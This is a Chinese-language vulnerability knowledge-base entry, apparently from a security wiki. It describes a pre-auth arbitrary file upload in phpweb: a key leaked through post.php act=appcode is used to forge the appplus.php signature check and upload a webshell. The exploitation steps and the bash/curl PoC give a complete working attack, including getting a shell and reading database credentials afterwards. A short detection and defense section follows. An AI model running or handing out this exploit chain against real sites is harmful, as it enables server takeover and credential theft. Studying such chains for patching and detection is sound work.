---
id: web-php-phpweb-post-appcode-secret-leak-appplus-upload
title: phpweb 前台任意文件上传：post.php act=appcode 回显 md5(strrev(dbUser.dbPass)) 密钥，appplus.php 用该密钥伪造 m 校验后上传 shell 到 update 目录
type: scenario
domain: web
path: web/php
technique: phpweb-secret-leak-forge-upload-signature
tags:
- phpweb
- php
- file-upload
- arbitrary-file-upload
- secret-leak
- signature-forge
- front-end
- getshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1229
  verified_at: '2026-12-14T07:30:33+08:00'
  notes: 已对照原文全文与全部5张图片核对；appplus.php第15行校验、post.php act=appcode泄露k与t、r_size大小自检、copy到update目录、shell执行均一致；修正一处版本表述；PoC为按源码重建，与图02-04逻辑一致
url: /docs/web/php/web-php-phpweb-post-appcode-secret-leak-appplus-upload/
draft: false
kb_aliases:
- phpweb 前台任意文件上传
- phpweb appplus 文件上传
- phpweb 安全性校验错误绕过
- post.php appcode 密钥泄露
- md5(strrev(dbUser.dbPass)) 泄露
- phpweb getshell
---

## 一句话结论

phpweb 的 `base/appplus.php` 上传点只用 `m == md5(md5(strrev($dbUser.$dbPass)) . t)` 做“安全性校验”，而 `base/post.php` 在 `act=appcode` 时把同一个 `md5(strrev($dbUser.$dbPass))` 直接回显；前台攻击者先从这个泄露接口取到密钥与 `t`，再在本地算出 `m`，即可通过校验把任意内容、任意扩展名的文件上传到 Web 可达的 `update/` 目录，直接拿到 shell。

## 原理

- **上传 sink 无过滤**：`base/appplus.php` 在 `act=="upload"` 分支取 `$_FILES["file"]`，只校验上传错误码和 `r_size`（要求 POST 的 `r_size` 等于文件实际大小，属完整性自检而非安全校验），随后 `copy($_FILES["file"]["tmp_name"], $ToFile)`；默认 `$ToPath="../update/"`、`$ToFile="../update/".$_FILES["file"]["name"]`，不检查扩展名、MIME 或内容，落点目录可被 Web 直接访问。
- **校验逻辑可伪造**：进入上传分支前有 `$k=md5(strrev($dbUser.$dbPass)); $md5=md5($k.$t); if($m!=$md5) exit;`——签名材料 `k` 是静态密钥、`t` 来自 POST 完全可控，因此只要知道 `k` 就能对任意 `t` 计算出合法 `m`，签名本身不提供任何防护。
- **密钥泄露点**：全局搜索 `md5(strrev($dbUser.$dbPass))` 共 4 处，其中 `base/post.php` 在 `switch($act)` 的 `case "appcode"` 分支执行 `$code="k=".md5(strrev($dbUser.$dbPass))."&t=".time(); echo $code; exit;`；`$act` 取自 `$_POST['act']` 完全可控，因此任何前台访问者都能让程序把密钥 `k` 连同当前时间 `t` 以 `k=...&t=...` 形式输出。
- **为什么成立**：两个问题同属一个密钥派生值——一个接口把它当“可公开输出”，另一个接口把它当“共享密钥”；攻击者用泄露值即可完成签名计算，整条链不需要任何账号，也不需要猜测 `dbUser/dbPass`。
- 原文测试环境为 phpweb V2.0.35（Windows XP + PHPnow），测试环境版本不作为受影响版本声明；原文未给出官方修复版本，使用前需按目标版本核实接口是否仍存在。

## 触发条件

- 目标部署 phpweb，且 `base/post.php` 与 `base/appplus.php` 可从前台访问（无需登录）。
- `base/post.php` 的 `act=appcode` 分支仍存在（泄露 `k` 与 `t`）。
- `base/appplus.php` 的上传分支仍使用 `md5($k.$t)` 校验，且默认落点 `../update/` 可被 Web 访问。
- 上传时 POST 的 `r_size` 需与实际文件字节数一致，否则进入“文件大小和原文件不匹配”错误分支。
- 目标 PHP 以 Web 进程权限运行，上传目录可写。

## 利用步骤

1. 请求 `base/post.php`，POST `act=appcode`，从响应 `k=<32位hex>&t=<unix时间戳>` 中取得密钥 `k` 与服务端时间 `t`。
2. 准备 shell 文件（如 phpinfo/一句话），计算其字节数作为 `r_size`，并本地计算 `m = md5(k . t)`（`k` 为 32 位 hex 字符串，直接与 `t` 拼接后做一次 md5）。
3. 向 `base/appplus.php` 以 multipart POST 提交 `act=upload`、`t`、`m`、`r_size` 与 `file`；校验通过后文件被 `copy` 到 `../update/<原文件名>`。
4. 访问 `http://target/<phpweb路径>/update/<文件名>` 验证解析执行；如未执行，检查目标是否对 update 目录禁用了 PHP 解析或文件名被改写。
5. 若 `path` 参数非空分支可用，可按源码确认是否可指定其他落点；默认分支固定为 `../update/`。
6. 获取 shell 后按 Web 进程权限读取数据库配置（`$dbUser/$dbPass` 所在配置文件）并评估横向影响。

## PoC

```bash
# 1) 泄露密钥 k 与服务端时间 t
curl -s 'http://target/phpweb/base/post.php' -d 'act=appcode'
# 输出形如：k=0123456789abcdef0123456789abcdef&t=1578300000

# 2) 计算签名（k 与 t 用上一步返回值）
K=0123456789abcdef0123456789abcdef
T=1578300000
M=$(php -r 'echo md5("'"$K$T"'");')

# 3) 伪造签名上传 shell（r_size 必须等于文件实际字节数）
SIZE=$(wc -c < shell.php)
curl -s 'http://target/phpweb/base/appplus.php' \
  -F 'act=upload' -F "t=$T" -F "m=$M" -F "r_size=$SIZE" \
  -F 'file=@shell.php;filename=shell.php'

# 4) 访问落点
curl -s 'http://target/phpweb/update/shell.php'
```

说明：`t` 取自泄露响应即可，服务端校验不要求它接近当前时间，重放不受时间窗限制；若上传响应报“文件大小和原文件不匹配”，重新核对 `r_size` 与文件字节数。

## 变体与关联

- **变体（泄露面）**：任何回显或可侧信道读出 `md5(strrev($dbUser.$dbPass))` 的接口都可替代 `post.php?act=appcode`；同值还出现在 `appfile.php`、`appborder.php`、`appplus.php` 自身，说明该派生值在多个脚本间共享，一旦泄露全部签名点同时失守。
- **变体（落点）**：`path` 非空分支可能允许指定其他目录（原文未展开）；默认 `../update/` 与站点同域，直接可解析。
- 关联：[[web-php-hadsky-filesmanager-arbitrary-file-write-getshell]]（另一 PHP 应用写文件 getshell 场景）；与“扩展名/内容校验绕过”类上传手法不同，本链的核心是签名材料可从另一接口直接泄露，属校验逻辑缺陷而非过滤绕过。
- 边界：`update/` 目录禁止 PHP 执行、或 `base/` 脚本被删除/加认证时，本链不能直接成立。

## 检测与防御

- **移除泄露点**：删除或加鉴权 `post.php` 的 `appcode` 分支等任何回显密钥派生值的调试接口；密钥类材料不得进入前端脚本输出。
- **修复上传**：`appplus.php` 上传点增加登录/权限校验、扩展名与内容白名单、随机文件名，落点目录禁止脚本执行（`php_admin_flag engine off` 或移出 Web 根）。
- **检测**：监控对 `base/post.php` 带 `act=appcode` 的请求及紧随其后对 `base/appplus.php` 的 multipart 上传；关注 `update/` 目录新增的 php/jsp 等可执行文件与响应体特征。
- **响应**：发现后删除恶意文件、轮换数据库凭据、排查同源 IP 的完整请求序列并回溯是否已有 WebShell 驻留。
